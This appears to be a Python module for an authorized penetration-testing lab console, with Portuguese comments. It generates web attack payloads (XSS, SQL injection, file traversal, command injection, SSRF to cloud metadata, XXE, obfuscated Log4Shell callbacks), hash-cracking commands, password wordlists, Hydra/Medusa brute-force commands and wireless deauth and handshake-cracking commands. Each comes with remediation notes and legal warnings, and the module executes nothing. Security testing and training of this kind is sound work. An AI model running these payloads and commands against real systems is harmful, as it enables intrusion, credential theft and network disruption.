"""Lógica determinística do laboratório de ataques autorizados.

As funções não executam comandos: apenas geram payloads, identificam formatos,
produzem wordlists controladas e montam comandos para uso manual em laboratório.
"""

from __future__ import annotations

import base64
import ipaddress
import re
import shlex
from urllib.parse import quote, urlsplit

from app.schemas.attack_tools import (
    CredentialCommandRequest,
    CredentialCommandResponse,
    HashCandidate,
    HashIdentifyRequest,
    HashIdentifyResponse,
    WebPayloadItem,
    WebPayloadRequest,
    WebPayloadResponse,
    WirelessPlanRequest,
    WirelessPlanResponse,
    WordlistRequest,
    WordlistResponse,
)

_SAFE_HOST_RE = re.compile(r"^[A-Za-z0-9.:-]{1,255}$")
_SAFE_PATH_RE = re.compile(r"^[A-Za-z0-9_./-]{1,240}$")
_SAFE_USER_RE = re.compile(r"^[A-Za-z0-9_.@-]{1,120}$")
_SAFE_IFACE_RE = re.compile(r"^[A-Za-z0-9_.-]{1,32}$")
_SAFE_FILE_RE = re.compile(r"^[A-Za-z0-9_.-]{1,80}$")
_MAC_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

_LEGAL_WARNING = (
    "Use somente em ativos próprios ou com autorização escrita. "
    "O console gera comandos para execução manual; nada é executado pelo servidor."
)

_WEB_CATEGORY_META: dict[str, dict[str, str]] = {
    "XSS": {
        "detection": "Reflexão do marcador em HTML, atributo, script ou sink DOM.",
        "impact": "Execução de JavaScript no navegador da vítima e roubo de sessão.",
        "remediation": "Codificar saída por contexto, usar CSP restritiva e sanitizar HTML.",
        "waf_notes": "Teste variações de caixa, entidades HTML e eventos alternativos para validar o WAF.",
    },
    "SQLI": {
        "detection": "Erro de banco, diferença booleana, atraso temporal ou união de colunas.",
        "impact": "Leitura/alteração não autorizada de dados e possível execução no banco.",
        "remediation": "Usar consultas parametrizadas, ORM seguro e menor privilégio no banco.",
        "waf_notes": "Valide normalização de comentários, espaços e codificação antes de concluir bloqueio.",
    },
    "LFI": {
        "detection": "Conteúdo de arquivo local ou erro de caminho na resposta.",
        "impact": "Leitura de segredos, configuração e possibilidade de execução via log poisoning.",
        "remediation": "Não aceitar caminhos do cliente; usar allowlist e canonicalização.",
        "waf_notes": "Teste traversal codificado, caminhos absolutos e wrappers PHP.",
    },
    "CMDI": {
        "detection": "Saída do comando, atraso ou erro de shell na resposta.",
        "impact": "Execução de comandos no servidor com o privilégio da aplicação.",
        "remediation": "Evitar shell; usar APIs nativas e allowlist de argumentos.",
        "waf_notes": "Valide separadores, pipes, substituição de comandos e newlines.",
    },
    "SSRF": {
        "detection": "Requisição do servidor para destino controlado, metadata ou rede interna.",
        "impact": "Acesso a serviços internos, metadata de nuvem e exfiltração.",
        "remediation": "Allowlist de destinos, resolver DNS e bloquear redes privadas/metadata.",
        "waf_notes": "Teste redirects, DNS rebinding, IPv6 e formatos alternativos de IP.",
    },
    "XXE": {
        "detection": "Leitura de arquivo local, requisição externa ou erro de parser XML.",
        "impact": "Leitura de arquivos, SSRF e, em alguns parsers, execução remota.",
        "remediation": "Desabilitar DTD/entidades externas e usar parser seguro.",
        "waf_notes": "Teste entidades internas, parâmetros externos e variações de DOCTYPE.",
    },
    "SSTI": {
        "detection": "Avaliação aritmética no template ou erro de expressão.",
        "impact": "Execução de código no mecanismo de template e no servidor.",
        "remediation": "Não concatenar entrada em templates; usar sandbox e contexto seguro.",
        "waf_notes": "Teste delimitadores de diferentes engines e filtros de acesso.",
    },
    "LOG4SHELL": {
        "detection": "Requisição de callback JNDI/LDAP ou erro no log do servidor.",
        "impact": "Execução remota de código em versões vulneráveis do Log4j.",
        "remediation": "Atualizar Log4j, remover lookups JNDI e bloquear egress.",
        "waf_notes": "Teste ofuscações com ${lower:}, ${env:} e separadores.",
    },
    "OPEN_REDIRECT": {
        "detection": "Redirecionamento para domínio externo controlado.",
        "impact": "Phishing com domínio confiável e roubo de tokens em fluxos OAuth.",
        "remediation": "Allowlist de destinos e validação de URL relativa no servidor.",
        "waf_notes": "Teste esquemas alternativos, barras extras e domínios parecidos.",
    },
}

_WEB_PAYLOADS: dict[str, tuple[tuple[str, str, str], ...]] = {
    "XSS": (
        ("XSS-01", "Script clássico", "<script>alert(1)</script>"),
        ("XSS-02", "Event handler em atributo", '" onmouseover="alert(1)'),
        ("XSS-03", "URI JavaScript", "javascript:alert(1)"),
        ("XSS-04", "SVG onload", "<svg onload=alert(1)>"),
    ),
    "SQLI": (
        ("SQLI-01", "Booleano clássico", "' OR '1'='1"),
        ("SQLI-02", "UNION SELECT", "' UNION SELECT NULL,NULL-- -"),
        ("SQLI-03", "Time-based PostgreSQL", "'; SELECT pg_sleep(5)-- -"),
        ("SQLI-04", "Erro MSSQL", "' AND 1=CONVERT(int,@@version)-- -"),
    ),
    "LFI": (
        ("LFI-01", "Traversal Linux", "../../../../etc/passwd"),
        ("LFI-02", "Traversal Windows", "..\\..\\..\\..\\windows\\win.ini"),
        ("LFI-03", "Wrapper PHP", "php://filter/convert.base64-encode/resource=index.php"),
    ),
    "CMDI": (
        ("CMDI-01", "Separador ponto e vírgula", "; id"),
        ("CMDI-02", "Pipe", "| whoami"),
        ("CMDI-03", "Substituição de comando", "$(id)"),
    ),
    "SSRF": (
        ("SSRF-01", "Metadata AWS", "http://169.254.169.254/latest/meta-data/"),
        ("SSRF-02", "Localhost", "http://127.0.0.1:80/"),
        ("SSRF-03", "Esquema file", "file:///etc/passwd"),
    ),
    "XXE": (
        ("XXE-01", "Entidade local Linux", '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'),
        ("XXE-02", "Entidade externa HTTP", '<!DOCTYPE x [<!ENTITY e SYSTEM "http://callback.example/x">]><x>&e;</x>'),
    ),
    "SSTI": (
        ("SSTI-01", "Jinja/Twig", "{{7*7}}"),
        ("SSTI-02", "Freemarker", "${7*7}"),
        ("SSTI-03", "ERB", "<%= 7*7 %>"),
    ),
    "LOG4SHELL": (
        ("LOG4SHELL-01", "JNDI LDAP", "${jndi:ldap://callback.example/a}"),
        ("LOG4SHELL-02", "JNDI com ofuscação", "${${lower:j}ndi:ldap://callback.example/a}"),
    ),
    "OPEN_REDIRECT": (
        ("OPEN_REDIRECT-01", "Destino externo", "https://evil.example/"),
        ("OPEN_REDIRECT-02", "Barras extras", "//evil.example/"),
        ("OPEN_REDIRECT-03", "Esquema alternativo", "javascript:alert(1)"),
    ),
}


def _encode_payload(value: str, encoding: str) -> str:
    if encoding == "RAW":
        return value
    if encoding == "URL":
        return quote(value, safe="")
    if encoding == "DOUBLE_URL":
        return quote(quote(value, safe=""), safe="")
    if encoding == "HTML_ENTITY":
        return "".join(f"&#{ord(char)};" for char in value)
    if encoding == "BASE64":
        return base64.b64encode(value.encode("utf-8")).decode("ascii")
    if encoding == "HEX":
        return value.encode("utf-8").hex()
    if encoding == "UNICODE":
        return "".join(f"\\u{ord(char):04x}" for char in value)
    raise ValueError("Codificação de payload inválida.")


def build_web_payloads(payload: WebPayloadRequest) -> WebPayloadResponse:
    """Seleciona payloads e aplica a codificação escolhida, sem enviar tráfego."""
    categories = (
        list(_WEB_PAYLOADS) if payload.category == "ALL" else [payload.category]
    )
    items: list[WebPayloadItem] = []
    for category in categories:
        meta = _WEB_CATEGORY_META[category]
        for payload_id, name, value in _WEB_PAYLOADS[category]:
            items.append(
                WebPayloadItem(
                    payload_id=payload_id,
                    category=category,
                    name=name,
                    payload=value,
                    encoded=_encode_payload(value, payload.encoding),
                    detection=meta["detection"],
                    impact=meta["impact"],
                    remediation=meta["remediation"],
                    waf_notes=meta["waf_notes"],
                )
            )

    curl_command: str | None = None
    if payload.target_url:
        parsed = urlsplit(payload.target_url.strip())
        if parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise ValueError("Informe uma URL HTTP ou HTTPS válida para o comando cURL.")
        data = shlex.quote(f"{payload.parameter}={items[0].encoded}")
        if payload.method == "GET":
            curl_command = (
                f"curl -sS -X GET {shlex.quote(payload.target_url.strip())} "
                f"--get --data-urlencode {data}"
            )
        else:
            curl_command = (
                f"curl -sS -X {payload.method} {shlex.quote(payload.target_url.strip())} "
                f"-H 'Content-Type: application/x-www-form-urlencoded' "
                f"--data-urlencode {data}"
            )

    return WebPayloadResponse(
        category=payload.category,
        encoding=payload.encoding,
        payloads=items,
        curl_command=curl_command,
        safety_notes=[
            _LEGAL_WARNING,
            "O comando cURL é apenas uma sugestão; o servidor não o executa.",
            "Payloads podem ser bloqueados por WAF/IDS; valide a resposta antes de concluir o resultado.",
            "Use um callback/domínio de laboratório, nunca um destino de terceiros.",
        ],
    )


_HASH_PATTERNS: tuple[
    tuple[re.Pattern[str], str, str, int | None, str | None, str], ...
] = (
    (
        re.compile(r"^\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}$"),
        "bcrypt",
        "HIGH",
        3200,
        "bcrypt",
        "Hash lento com salt; adequado para armazenamento de senhas.",
    ),
    (
        re.compile(r"^\$argon2(?:id|i|d)\$"),
        "Argon2",
        "HIGH",
        None,
        "argon2",
        "Formato moderno; confirme o modo no hashcat/john da versão instalada.",
    ),
    (
        re.compile(r"^\$6\$"),
        "SHA-512 crypt",
        "HIGH",
        1800,
        "sha512crypt",
        "Formato clássico de /etc/shadow em Linux.",
    ),
    (
        re.compile(r"^\$5\$"),
        "SHA-256 crypt",
        "HIGH",
        7400,
        "sha256crypt",
        "Formato clássico de /etc/shadow em Linux.",
    ),
    (
        re.compile(r"^\$1\$"),
        "MD5 crypt",
        "HIGH",
        500,
        "md5crypt",
        "Formato legado; substitua por Argon2id.",
    ),
    (
        re.compile(r"^\$krb5tgs\$"),
        "Kerberoast TGS",
        "HIGH",
        13100,
        "krb5tgs",
        "Ticket de serviço Kerberos; requer contexto de domínio.",
    ),
    (
        re.compile(r"^[^:]+::[^:]+:[A-Fa-f0-9]{16}:[A-Fa-f0-9]{32}:[A-Fa-f0-9]+$"),
        "NetNTLMv2",
        "HIGH",
        5600,
        "netntlmv2",
        "Resposta de autenticação de rede; trate como credencial sensível.",
    ),
    (
        re.compile(r"^[A-Fa-f0-9]{128}$"),
        "SHA-512",
        "HIGH",
        1700,
        "raw-sha512",
        "Hash bruto de 512 bits.",
    ),
    (
        re.compile(r"^[A-Fa-f0-9]{64}$"),
        "SHA-256",
        "HIGH",
        1400,
        "raw-sha256",
        "Hash bruto de 256 bits.",
    ),
    (
        re.compile(r"^[A-Fa-f0-9]{40}$"),
        "SHA-1",
        "HIGH",
        100,
        "raw-sha1",
        "Hash legado; prefira SHA-256/512 para integridade.",
    ),
    (
        re.compile(r"^[A-Fa-f0-9]{32}$"),
        "MD5 ou NTLM",
        "MEDIUM",
        0,
        "raw-md5",
        "32 hex pode ser MD5 ou NTLM; confirme a origem antes de escolher o modo.",
    ),
)


def identify_hash(payload: HashIdentifyRequest) -> HashIdentifyResponse:
    """Identifica formatos prováveis e monta comandos de auditoria, sem quebrar o hash."""
    value = payload.hash_value.strip()
    candidates: list[HashCandidate] = []
    for pattern, hash_type, confidence, mode, john, notes in _HASH_PATTERNS:
        if not pattern.search(value):
            continue
        candidates.append(
            HashCandidate(
                hash_type=hash_type,
                confidence=confidence,  # type: ignore[arg-type]
                hashcat_mode=mode,
                john_format=john,
                notes=notes,
            )
        )
        if hash_type == "MD5 ou NTLM":
            candidates.append(
                HashCandidate(
                    hash_type="NTLM",
                    confidence="MEDIUM",
                    hashcat_mode=1000,
                    john_format="nt",
                    notes="Formato comum em hashes de senha do Windows.",
                )
            )
    commands: list[str] = []
    for candidate in candidates:
        if candidate.hashcat_mode is not None:
            commands.append(
                f"hashcat -m {candidate.hashcat_mode} -a 0 hash.txt "
                "/usr/share/wordlists/rockyou.txt"
            )
        if candidate.john_format:
            commands.append(f"john --format={candidate.john_format} hash.txt")
    return HashIdentifyResponse(
        candidates=candidates,
        commands=list(dict.fromkeys(commands)),
        notes=[
            "Nenhum hash foi quebrado ou enviado para serviço externo.",
            "Execute os comandos apenas em laboratório com hashes próprios.",
            "Confirme o formato com `hashid`/`hash-identifier` antes de usar wordlists.",
        ],
    )


def _leet_variants(word: str) -> set[str]:
    table = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0", "s": "5", "t": "7"})
    lowered = word.lower()
    fully = lowered.translate(table)
    partial = "".join(
        table[ord(char)] if index % 2 == 0 and ord(char) in table else char
        for index, char in enumerate(lowered)
    )
    return {fully, partial}


def generate_wordlist(payload: WordlistRequest) -> WordlistResponse:
    """Gera candidatos determinísticos e limitados a partir de palavras-base."""
    years = [str(year) for year in range(2020, 2027)] if payload.include_years else []
    suffixes = ["!", "@", "#", "123", "1234", "!2026"] if payload.include_suffixes else [""]
    ordered: list[str] = []
    seen: set[str] = set()

    def add(value: str) -> None:
        if value and value not in seen:
            seen.add(value)
            ordered.append(value)

    for raw in payload.base_words:
        base = raw.strip()
        if not base:
            continue
        base = re.sub(r"\s+", "", base)[:40]
        if not base:
            continue
        variants = [base, base.lower(), base.upper(), base.capitalize()]
        if payload.leetspeak:
            variants.extend(sorted(_leet_variants(base)))
        for variant in variants:
            add(variant)
        for variant in variants:
            for suffix in suffixes:
                add(f"{variant}{suffix}")
            for year in years:
                add(f"{variant}{year}")
                add(f"{variant}@{year}")
    selected = ordered[: payload.max_results]
    return WordlistResponse(
        count=len(selected),
        words=selected,
        notes=[
            "Lista gerada localmente; nenhum serviço externo foi consultado.",
            "Use somente contra contas e sistemas com autorização.",
            "Aplique rate limiting e monitore bloqueio de conta durante o teste.",
        ],
    )


def _validate_target_host(value: str) -> str:
    host = value.strip()
    if not _SAFE_HOST_RE.fullmatch(host):
        raise ValueError("Host inválido. Use hostname ou IP sem caracteres de shell.")
    try:
        ipaddress.ip_address(host)
    except ValueError:
        if " " in host or host.startswith("-") or ".." in host:
            raise ValueError("Hostname inválido para o construtor de comandos.") from None
    return host


def _validate_path(value: str, label: str) -> str:
    path = value.strip()
    if not _SAFE_PATH_RE.fullmatch(path) or ".." in path:
        raise ValueError(f"{label} contém caracteres não permitidos.")
    return path


def build_credential_commands(
    payload: CredentialCommandRequest,
) -> CredentialCommandResponse:
    """Monta comandos Hydra/Medusa com limites de threads, sem executá-los."""
    host = _validate_target_host(payload.target_host)
    wordlist = _validate_path(payload.wordlist_path, "Caminho da wordlist")
    username = "admin"
    if payload.username:
        if not _SAFE_USER_RE.fullmatch(payload.username.strip()):
            raise ValueError("Nome de usuário inválido para o construtor de comandos.")
        username = payload.username.strip()

    port = f" -s {payload.port}" if payload.port else ""
    user = shlex.quote(username)
    words = shlex.quote(wordlist)
    host_q = shlex.quote(host)
    if payload.service == "http-post-form":
        hydra = (
            f"hydra -l {user} -P {words} -t {payload.threads} -f -V{port} {host_q} "
            "http-post-form "
            '"/login:username=^USER^&password=^PASS^:F=incorrect"'
        )
        medusa = (
            f"medusa -h {host_q} -u {user} -P {words} -M http -t {payload.threads} -f"
        )
    elif payload.service == "http-get":
        hydra = (
            f"hydra -l {user} -P {words} -t {payload.threads} -f -V{port} {host_q} "
            "http-get /"
        )
        medusa = (
            f"medusa -h {host_q} -u {user} -P {words} -M http -t {payload.threads} -f"
        )
    else:
        module = {
            "ssh": "ssh",
            "ftp": "ftp",
            "rdp": "rdp",
            "smb": "smbnt",
            "telnet": "telnet",
            "mysql": "mysql",
            "postgres": "postgres",
        }[payload.service]
        hydra = (
            f"hydra -l {user} -P {words} -t {payload.threads} -f -V{port} "
            f"{host_q} {payload.service}"
        )
        medusa = (
            f"medusa -h {host_q} -u {user} -P {words} -M {module} "
            f"-t {payload.threads} -f"
        )

    return CredentialCommandResponse(
        hydra=hydra,
        medusa=medusa,
        notes=[
            _LEGAL_WARNING,
            "Nenhum comando é executado pelo backend.",
            "Mantenha threads baixas para evitar bloqueio de conta e degradação do serviço.",
            "Prefira contas e credenciais de laboratório; nunca use dados reais de terceiros.",
        ],
    )


def build_wireless_plan(payload: WirelessPlanRequest) -> WirelessPlanResponse:
    """Gera passos/comandos wireless para um exercício autorizado, sem executar."""
    interface = payload.interface.strip()
    if not _SAFE_IFACE_RE.fullmatch(interface):
        raise ValueError("Interface wireless inválida.")
    capture_file = payload.capture_file.strip()
    if not _SAFE_FILE_RE.fullmatch(capture_file):
        raise ValueError("Nome do arquivo de captura inválido.")
    bssid = (payload.bssid or "").strip()
    if payload.action in {"CAPTURE", "DEAUTH"} and not _MAC_RE.fullmatch(bssid):
        raise ValueError("Informe um BSSID no formato AA:BB:CC:DD:EE:FF.")
    if payload.action == "DEAUTH" and payload.channel is None:
        raise ValueError("Informe o canal do AP para o exercício de deauth.")
    channel = f" --channel {payload.channel}" if payload.channel else ""
    wordlist = _validate_path(payload.wordlist_path, "Caminho da wordlist")
    bssid_q = shlex.quote(bssid) if bssid else ""
    iface_q = shlex.quote(interface)
    capture_q = shlex.quote(capture_file)
    words_q = shlex.quote(wordlist)

    steps: list[str] = []
    commands: list[str] = []
    if payload.action == "MONITOR":
        steps = [
            "Coloque a interface em modo monitor.",
            "Confirme o nome da interface monitor criada (ex.: wlan0mon).",
        ]
        commands = [
            "sudo airmon-ng check kill",
            f"sudo airmon-ng start {iface_q}",
            "iw dev",
        ]
    elif payload.action == "CAPTURE":
        steps = [
            "Identifique o BSSID e o canal do AP autorizado.",
            "Capture somente o tráfego do AP alvo.",
            "Mantenha a captura curta e armazene o PCAP em local protegido.",
        ]
        commands = [
            (
                f"sudo airodump-ng{bssid and f' --bssid {bssid_q}'}{channel} "
                f"-w {capture_q} {iface_q}"
            ),
        ]
    elif payload.action == "DEAUTH":
        steps = [
            "Confirme que o AP e os clientes pertencem ao laboratório.",
            "Execute um número mínimo de frames de deauth para observar a reconexão.",
            "Só execute após autorização escrita do responsável pela rede.",
        ]
        commands = [
            f"sudo aireplay-ng --deauth 5 -a {bssid_q} --channel {payload.channel} {iface_q}",
        ]
    elif payload.action == "HANDSHAKE":
        steps = [
            "Verifique se o handshake WPA/WPA2 foi capturado.",
            "Analise o arquivo com aircrack-ng antes de tentar qualquer wordlist.",
        ]
        commands = [f"sudo aircrack-ng {capture_q}-01.cap"]
    else:
        steps = [
            "Use uma wordlist própria e um handshake obtido em laboratório.",
            "Execute o ataque offline e documente tempo, tentativas e resultado.",
        ]
        commands = [f"sudo aircrack-ng -w {words_q} {capture_q}-01.cap"]

    return WirelessPlanResponse(
        action=payload.action,
        steps=steps,
        commands=commands,
        notes=[
            "A interface precisa suportar modo monitor e injeção.",
            "Nenhum comando é executado pelo backend.",
            "Capture apenas redes próprias ou explicitamente autorizadas.",
        ],
        legal_warning=_LEGAL_WARNING,
    )
